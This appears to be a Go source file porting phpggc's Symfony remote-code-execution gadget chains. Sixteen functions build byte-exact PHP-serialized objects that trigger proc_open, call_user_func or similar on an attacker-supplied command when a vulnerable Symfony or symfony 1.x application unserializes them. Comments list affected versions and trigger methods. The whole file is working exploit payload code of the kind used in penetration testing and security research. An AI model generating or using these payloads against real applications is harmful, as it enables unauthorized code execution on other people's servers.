package php

import "time"

// This file ports the gadget chains in phpggc/gadgetchains/Symfony/RCE.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. Affected version ranges and gadget
// vectors are documented per-chain; see README.md for the catalog.

// SymfonyRCE1 builds the Symfony v3.1.0-v3.4.34 Command chain by cfreal:
// ApcuAdapter -> AbstractAdapter::__destruct fires mergeByLifetime
// (set to proc_open) on the deferred set (the command). Vector:
// __destruct.
func SymfonyRCE1(command string) []byte {
	return Dump(Object(
		"Symfony\\Component\\Cache\\Adapter\\ApcuAdapter",
		Priv("Symfony\\Component\\Cache\\Adapter\\AbstractAdapter", "mergeByLifetime", Str("proc_open")),
		Priv("Symfony\\Component\\Cache\\Adapter\\AbstractAdapter", "namespace", ArrayOf()),
		Priv("Symfony\\Component\\Cache\\Adapter\\AbstractAdapter", "deferred", Str(command)),
	))
}

// symfonyPhpEngineTemplate builds the shared inner gadget used by RCE/2
// / RCE/3: a Templating PhpEngine whose StringStorage cache holds the
// PHP code to eval at render time.
func symfonyPhpEngineTemplate(wrappedCode string) Node {
	return Object(
		"Symfony\\Component\\Finder\\Expression\\Expression",
		Priv("Symfony\\Component\\Finder\\Expression\\Expression", "value", Object(
			"Symfony\\Component\\Templating\\PhpEngine",
			Prot("parser", Object("Symfony\\Component\\Templating\\TemplateNameParser")),
			Prot("cache", ArrayOf(Entry(Str(""), Object(
				"Symfony\\Component\\Templating\\Storage\\StringStorage",
				Prot("template", Str(wrappedCode)),
			)))),
			Prot("current", Object("Symfony\\Component\\Templating\\TemplateReference")),
			Prot("globals", ArrayOf()),
		)),
	)
}

// SymfonyRCE2 builds the Symfony 2.3.42-2.6 PHPCode chain by cfreal:
// ProcessPipes -> Expression -> PhpEngine. Vector: __destruct.
func SymfonyRCE2(code string) []byte {
	wrapped := "<?php " + code + ";die(); ?>"

	return Dump(Object(
		"Symfony\\Component\\Process\\ProcessPipes",
		Priv("Symfony\\Component\\Process\\ProcessPipes", "files", ArrayOf(
			Entry(Int(0), symfonyPhpEngineTemplate(wrapped)),
		)),
	))
}

// SymfonyRCE3 builds the Symfony 2.6-2.8.32 PHPCode chain by cfreal:
// WindowsPipes -> Expression -> PhpEngine. Vector: __destruct.
func SymfonyRCE3(code string) []byte {
	wrapped := "<?php " + code + ";die(); ?>"

	return Dump(Object(
		"Symfony\\Component\\Process\\Pipes\\WindowsPipes",
		Priv("Symfony\\Component\\Process\\Pipes\\WindowsPipes", "files", ArrayOf(
			Entry(Int(0), symfonyPhpEngineTemplate(wrapped)),
		)),
	))
}

// SymfonyRCE4 builds the Symfony 3.4.0-34 / 4.2.0-11 / 4.3.0-7 chain by
// Bee13oy: TagAwareAdapter -> ProxyAdapter with setInnerItem=function.
// Vector: __destruct.
func SymfonyRCE4(function, parameter string) []byte {
	cacheItem := Object(
		"Symfony\\Component\\Cache\\CacheItem",
		Prot("poolHash", Int(1)),
		Prot("innerItem", Str(parameter)),
	)
	proxy := Object(
		"Symfony\\Component\\Cache\\Adapter\\ProxyAdapter",
		Priv("Symfony\\Component\\Cache\\Adapter\\ProxyAdapter", "poolHash", Int(1)),
		Priv("Symfony\\Component\\Cache\\Adapter\\ProxyAdapter", "setInnerItem", Str(function)),
	)

	return Dump(Object(
		"Symfony\\Component\\Cache\\Adapter\\TagAwareAdapter",
		Priv("Symfony\\Component\\Cache\\Adapter\\TagAwareAdapter", "deferred", ArrayOf(
			Entry(Int(0), cacheItem),
		)),
		Priv("Symfony\\Component\\Cache\\Adapter\\TagAwareAdapter", "pool", proxy),
	))
}

// SymfonyRCE5 builds the Symfony 5.2.* chain by Bee13oy: DumpDataCollector
// -> FormErrorIterator (nested) -> RedisProxy -> Dumper -> ProxyAdapter
// -> NullAdapter with createCacheItem=function. Vector: __destruct.
func SymfonyRCE5(function, parameter string) []byte {
	nullAdapter := Object(
		"Symfony\\Component\\Cache\\Adapter\\NullAdapter",
		Priv("Symfony\\Component\\Cache\\Adapter\\NullAdapter", "createCacheItem", Str(function)),
	)
	proxyAdapter := Object(
		"Symfony\\Component\\Cache\\Adapter\\ProxyAdapter",
		Priv("Symfony\\Component\\Cache\\Adapter\\ProxyAdapter", "createCacheItem", Str("dd")),
		Priv("Symfony\\Component\\Cache\\Adapter\\ProxyAdapter", "namespace", Str("")),
		Priv("Symfony\\Component\\Cache\\Adapter\\ProxyAdapter", "pool", nullAdapter),
	)
	dumper := Object(
		"Symfony\\Component\\Console\\Helper\\Dumper",
		Priv("Symfony\\Component\\Console\\Helper\\Dumper", "handler", ArrayOf(
			Entry(Int(0), proxyAdapter),
			Entry(Int(1), Str("getItem")),
		)),
	)
	redis := Object(
		"Symfony\\Component\\Cache\\Traits\\RedisProxy",
		Priv("Symfony\\Component\\Cache\\Traits\\RedisProxy", "redis", Str(parameter)),
		Priv("Symfony\\Component\\Cache\\Traits\\RedisProxy", "initializer", dumper),
	)
	innerForm := Object(
		"Symfony\\Component\\Form\\FormErrorIterator",
		Pub("form", redis),
		Priv("Symfony\\Component\\Form\\FormErrorIterator", "errors", ArrayOf()),
	)
	outerForm := Object(
		"Symfony\\Component\\Form\\FormErrorIterator",
		Pub("form", Null()),
		Priv("Symfony\\Component\\Form\\FormErrorIterator", "errors", ArrayOf(
			Entry(Int(0), innerForm),
		)),
	)
	dataEntry := ArrayOf(
		Entry(Str("data"), Str("1")),
		Entry(Str("name"), outerForm),
		Entry(Str("file"), Str("3")),
		Entry(Str("line"), Str("4")),
	)

	return Dump(Object(
		"Symfony\\Component\\HttpKernel\\DataCollector\\DumpDataCollector",
		Prot("data", ArrayOf(
			Entry(Int(0), dataEntry),
			Entry(Int(1), Null()),
			Entry(Int(2), Null()),
		)),
		Priv("Symfony\\Component\\HttpKernel\\DataCollector\\DumpDataCollector", "stopwatch", Null()),
		Priv("Symfony\\Component\\HttpKernel\\DataCollector\\DumpDataCollector", "fileLinkFormat", Null()),
		Priv("Symfony\\Component\\HttpKernel\\DataCollector\\DumpDataCollector", "dataCount", Int(0)),
		Priv("Symfony\\Component\\HttpKernel\\DataCollector\\DumpDataCollector", "isCollected", Bool(false)),
		Priv("Symfony\\Component\\HttpKernel\\DataCollector\\DumpDataCollector", "clonesCount", Int(0)),
		Priv("Symfony\\Component\\HttpKernel\\DataCollector\\DumpDataCollector", "clonesIndex", Int(0)),
	))
}

// SymfonyRCE6 builds the Symfony v3.4.0-BETA4-v3.4.49 / v4.0.0-BETA4-
// v4.1.13 Command chain by cfreal: ImportConfigurator -> RedisProxy
// -> InstanceofConfigurator -> Psr6Cache -> PhpArrayAdapter with
// createCacheItem=proc_open and values[command]=[]. Vector: __destruct.
func SymfonyRCE6(command string) []byte {
	phpArray := Object(
		"Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter",
		Priv("Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter", "values", ArrayOf(
			Entry(Str(command), ArrayOf()),
		)),
		Priv("Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter", "createCacheItem", Str("proc_open")),
	)
	psr6 := Object(
		"Symfony\\Component\\Cache\\Simple\\Psr6Cache",
		Priv("Symfony\\Component\\Cache\\Simple\\Psr6Cache", "pool", phpArray),
	)
	instanceOf := Object(
		"Symfony\\Component\\DependencyInjection\\Loader\\Configurator\\InstanceofConfigurator",
		Prot("parent", psr6),
	)
	redis := Object(
		"Symfony\\Component\\Cache\\Traits\\RedisProxy",
		Priv("Symfony\\Component\\Cache\\Traits\\RedisProxy", "initializer", instanceOf),
		Priv("Symfony\\Component\\Cache\\Traits\\RedisProxy", "redis", Str(command)),
	)

	return Dump(Object(
		"Symfony\\Component\\Routing\\Loader\\Configurator\\ImportConfigurator",
		Priv("Symfony\\Component\\Routing\\Loader\\Configurator\\ImportConfigurator", "parent", redis),
	))
}

// SymfonyRCE7 builds the Symfony v3.2.0-v3.4.34 / v4.0.0-v4.2.11 /
// v4.3.0-v4.3.7 chain by cfreal: TagAwareAdapter with deferred=parameter
// and getTagsByKey=function. Vector: __destruct.
func SymfonyRCE7(function, parameter string) []byte {
	return Dump(Object(
		"Symfony\\Component\\Cache\\Adapter\\TagAwareAdapter",
		Priv("Symfony\\Component\\Cache\\Adapter\\TagAwareAdapter", "deferred", Str(parameter)),
		Priv("Symfony\\Component\\Cache\\Adapter\\TagAwareAdapter", "getTagsByKey", Str(function)),
	))
}

// SymfonyRCE8 builds the Symfony v3.4.0-v4.4.18 / v5.0.0-v5.2.1 chain by
// Bee13oy: AliasConfigurator -> RewindableGenerator -> Router whose
// matcher_class is a CustomFilterIterator with context=[function] and
// collection=ArrayIterator carrying [parameter]. Vector: __destruct.
func SymfonyRCE8(function, parameter string) []byte {
	router := Object(
		"Symfony\\Component\\Routing\\Router",
		Prot("matcher", Null()),
		Prot("context", ArrayOf(Entry(Int(0), Str(function)))),
		Prot("collection", Object(
			"ArrayIterator",
			IndexedProp(0, Int(0)),
			IndexedProp(1, ArrayOf(Entry(Int(0), Str(parameter)))),
			IndexedProp(2, ArrayOf()),
			IndexedProp(3, Null()),
		)),
		Prot("options", ArrayOf(
			Entry(Str("matcher_class"), Str("\\Symfony\\Component\\Finder\\Iterator\\CustomFilterIterator")),
			Entry(Str("cache_dir"), Null()),
		)),
	)
	gen := Object(
		"Symfony\\Component\\DependencyInjection\\Argument\\RewindableGenerator",
		Priv("Symfony\\Component\\DependencyInjection\\Argument\\RewindableGenerator", "generator", ArrayOf(
			Entry(Int(0), router),
			Entry(Int(1), Str("getMatcher")),
		)),
	)

	return Dump(Object(
		"Symfony\\Component\\DependencyInjection\\Loader\\Configurator\\AliasConfigurator",
		Priv("Symfony\\Component\\DependencyInjection\\Loader\\Configurator\\AbstractServiceConfigurator", "defaultTags", gen),
	))
}

// SymfonyRCE9 builds the Symfony 2.6.0-4.4.18 chain by ambionics:
// WindowsPipes -> SortableIterator -> ArrayObject -> call_user_func
// fires function(parameter). Vector: __destruct.
func SymfonyRCE9(function, parameter string) []byte {
	arrObj := Object(
		"ArrayObject",
		IndexedProp(0, Int(0)),
		IndexedProp(1, ArrayOf(
			Entry(Int(0), Str(function)),
			Entry(Int(1), Str(parameter)),
		)),
		IndexedProp(2, ArrayOf()),
		IndexedProp(3, Null()),
	)
	sortable := Object(
		"Symfony\\Component\\Finder\\Iterator\\SortableIterator",
		Priv("Symfony\\Component\\Finder\\Iterator\\SortableIterator", "iterator", arrObj),
		Priv("Symfony\\Component\\Finder\\Iterator\\SortableIterator", "sort", Str("call_user_func")),
	)

	return Dump(Object(
		"Symfony\\Component\\Process\\Pipes\\WindowsPipes",
		Priv("Symfony\\Component\\Process\\Pipes\\WindowsPipes", "fileHandles", sortable),
	))
}

// SymfonyRCE10 builds the Symfony 2.0.4-5.4.24 chain by ambionics:
// BrowserKit Response -> SortableIterator -> ArrayObject. Vector:
// __toString (Response is castable to string in the BrowserKit dump).
func SymfonyRCE10(function, parameter string) []byte {
	arrObj := Object(
		"ArrayObject",
		IndexedProp(0, Int(0)),
		IndexedProp(1, ArrayOf(
			Entry(Int(0), Str(function)),
			Entry(Int(1), Str(parameter)),
		)),
		IndexedProp(2, ArrayOf()),
		IndexedProp(3, Null()),
	)
	sortable := Object(
		"Symfony\\Component\\Finder\\Iterator\\SortableIterator",
		Priv("Symfony\\Component\\Finder\\Iterator\\SortableIterator", "iterator", arrObj),
		Priv("Symfony\\Component\\Finder\\Iterator\\SortableIterator", "sort", Str("call_user_func")),
	)

	return Dump(Object(
		"Symfony\\Component\\BrowserKit\\Response",
		Priv("Symfony\\Component\\BrowserKit\\Response", "headers", sortable),
	))
}

// SymfonyRCE11 builds the Symfony 2.0.4-5.4.24 chain by ambionics:
// AnonymousToken (Custom serialize) -> ConstraintViolationList ->
// SortableIterator -> nested ConstraintViolationList -> array[function,
// parameter]. Vector: __destruct via Custom serialize wrapper.
func SymfonyRCE11(function, parameter string) []byte {
	innerList := Object(
		"Symfony\\Component\\Validator\\ConstraintViolationList",
		Priv("Symfony\\Component\\Validator\\ConstraintViolationList", "violations", ArrayOf(
			Entry(Int(0), Str(function)),
			Entry(Int(1), Str(parameter)),
		)),
	)
	sortable := Object(
		"Symfony\\Component\\Finder\\Iterator\\SortableIterator",
		Priv("Symfony\\Component\\Finder\\Iterator\\SortableIterator", "iterator", innerList),
		Priv("Symfony\\Component\\Finder\\Iterator\\SortableIterator", "sort", Str("call_user_func")),
	)
	outerList := Object(
		"Symfony\\Component\\Validator\\ConstraintViolationList",
		Priv("Symfony\\Component\\Validator\\ConstraintViolationList", "violations", sortable),
	)
	body := ArrayOf(
		Entry(Int(0), Null()),
		Entry(Int(1), outerList),
	)

	return Dump(Custom("Symfony\\Component\\Security\\Core\\Authentication\\Token\\AnonymousToken", body))
}

// symfonyOutputEscaperArrayDecorator is the legacy Symfony 1.x decorator
// used by RCE/12 / RCE/13 / RCE/15 / RCE/16: __toString fires the
// escapingMethod (e.g. system) on the wrapped value.
func symfonyOutputEscaperArrayDecorator(function, parameter string) Node {
	return Object(
		"sfOutputEscaperArrayDecorator",
		Prot("value", ArrayOf(Entry(Int(0), Str(parameter)))),
		Prot("escapingMethod", Str(function)),
	)
}

// SymfonyRCE12 builds the symfony 1.3.0-1.5.13~17 chain by ambionics:
// Swift_KeyCache_DiskKeyCache -> sfOutputEscaperArrayDecorator with
// _keys = decorator that resolves to function(parameter). Note: phpggc
// emits the indexed value at i:1 (not i:0) for this chain. Vector:
// __destruct.
func SymfonyRCE12(function, parameter string) []byte {
	decorator := Object(
		"sfOutputEscaperArrayDecorator",
		Prot("value", ArrayOf(Entry(Int(1), Str(parameter)))),
		Prot("escapingMethod", Str(function)),
	)

	return Dump(Object(
		"Swift_KeyCache_DiskKeyCache",
		Priv("Swift_KeyCache_DiskKeyCache", "_path", Str("thispathshouldneverexists")),
		Priv("Swift_KeyCache_DiskKeyCache", "_keys", decorator),
	))
}

// SymfonyRCE13 builds the symfony 1.2.0-1.2.12 chain by ambionics:
// sfDoctrinePager (Custom serialize) -> sfOutputEscaperArrayDecorator.
// Vector: Serializable.
func SymfonyRCE13(function, parameter string) []byte {
	body := symfonyOutputEscaperArrayDecorator(function, parameter)

	return Dump(Custom("sfDoctrinePager", body))
}

// SymfonyRCE14 builds the symfony 1.2.0-1.2.12 chain by ambionics:
// PropelDateTime with tzString = sfOutputEscaperObjectDecorator wrapping
// sfCultureInfo. Vector: __wakeup. when fixes the datetime; tests pin
// a frozen timestamp for byte-equality against testdata.
func SymfonyRCE14(function, parameter string, when time.Time) []byte {
	dateStr := when.UTC().Format("2006-01-02 15:04:05.000000")
	culture := Object(
		"sfCultureInfo",
		Prot("dataFileExt", Str(".dat")),
		Prot("data", ArrayOf()),
		Prot("culture", Str(parameter)),
		Prot("dataDir", Null()),
		Prot("dataFiles", ArrayOf()),
		Prot("dateTimeFormat", Null()),
		Prot("numberFormat", Null()),
		Prot("properties", ArrayOf()),
	)
	decorator := Object(
		"sfOutputEscaperObjectDecorator",
		Prot("value", culture),
		Prot("escapingMethod", Str(function)),
	)

	return Dump(Object(
		"PropelDateTime",
		Pub("date", Str(dateStr)),
		Pub("timezone_type", Int(3)),
		Pub("timezone", Str("UTC")),
		Priv("PropelDateTime", "dateString", Null()),
		Priv("PropelDateTime", "tzString", decorator),
	))
}

// SymfonyRCE15 builds the symfony 1.0.0-1.1.9 chain by ambionics:
// MySQLiTableInfo with columns = sfOutputEscaperArrayDecorator. Vector:
// __wakeup.
func SymfonyRCE15(function, parameter string) []byte {
	return Dump(Object(
		"MySQLiTableInfo",
		Prot("name", Null()),
		Prot("columns", symfonyOutputEscaperArrayDecorator(function, parameter)),
		Prot("foreignKeys", ArrayOf()),
		Prot("indexes", ArrayOf()),
		Prot("primaryKey", Null()),
		Prot("pkLoaded", Bool(false)),
		Prot("fksLoaded", Bool(false)),
		Prot("indexesLoaded", Bool(false)),
		Prot("colsLoaded", Bool(false)),
		Prot("vendorLoaded", Bool(false)),
		Prot("vendorSpecificInfo", ArrayOf()),
		Prot("conn", Null()),
		Prot("database", Null()),
		Prot("dblink", Null()),
		Prot("dbname", Null()),
	))
}

// SymfonyRCE16 builds the symfony 1.1.0-1.5.18 chain by ambionics:
// sfNamespacedParameterHolder (Custom serialize) ->
// sfOutputEscaperArrayDecorator. Vector: Serializable.
func SymfonyRCE16(function, parameter string) []byte {
	body := symfonyOutputEscaperArrayDecorator(function, parameter)

	return Dump(Custom("sfNamespacedParameterHolder", body))
}
